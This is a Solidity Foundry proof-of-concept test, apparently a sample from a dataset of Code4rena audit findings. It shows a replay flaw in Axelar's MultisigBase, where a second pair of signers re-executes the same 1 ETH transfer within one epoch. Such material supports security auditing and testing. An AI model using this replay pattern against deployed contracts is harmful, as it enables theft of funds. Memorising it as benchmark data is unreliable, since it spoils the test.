// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2023-07-axelar__M7
// Bug: MultisigBase.onlySigners zeroes voteCount and hasVoted in the same epoch after execution, allowing remaining signers to re-execute the same proposal.
// Test: 4 signers with threshold 2; s1+s2 execute a 1 ETH transfer, then s3+s4 submit the same call in the same epoch and re-execute it a second time.
pragma solidity ^0.8.9;

import "forge-std/Test.sol";
import "../../contracts/code4rena/2023-07-axelar/M7_RemoteAddressValidator/MultisigBase.sol";

contract MultisigHarness is MultisigBase {
    uint256 public executionCount;

    constructor(address[] memory accounts, uint256 threshold) MultisigBase(accounts, threshold) {}

    function executeTransfer(address payable recipient, uint256 amount) external onlySigners {
        executionCount++;
        (bool ok, ) = recipient.call{value: amount}("");
        require(ok, "transfer failed");
    }

    receive() external payable {}
}

contract RemoteAddressValidatorPocTest is Test {
    MultisigHarness public multisig;
    address public s1 = address(0x101);
    address public s2 = address(0x102);
    address public s3 = address(0x103);
    address public s4 = address(0x104);
    address payable public recipient = payable(address(0x999));

    function setUp() public {
        address[] memory accounts = new address[](4);
        accounts[0] = s1;
        accounts[1] = s2;
        accounts[2] = s3;
        accounts[3] = s4;

        multisig = new MultisigHarness(accounts, 2);
        vm.deal(address(multisig), 5 ether);
    }

    function test_onlySigners_reexecutesSameProposalInSameEpoch() public {
        vm.prank(s1);
        multisig.executeTransfer(recipient, 1 ether);
        assertEq(multisig.executionCount(), 0);

        // Threshold reached -> executes once and resets voteCount & hasVoted
        vm.prank(s2);
        multisig.executeTransfer(recipient, 1 ether);
        assertEq(multisig.executionCount(), 1);
        assertEq(recipient.balance, 1 ether);

        // Remaining signers s3 and s4 vote for the exact same proposal in the same epoch
        vm.prank(s3);
        multisig.executeTransfer(recipient, 1 ether);
        vm.prank(s4);
        multisig.executeTransfer(recipient, 1 ether);

        // Proposal re-executed a second time
        assertEq(multisig.executionCount(), 2);
        assertEq(recipient.balance, 2 ether);
    }
}
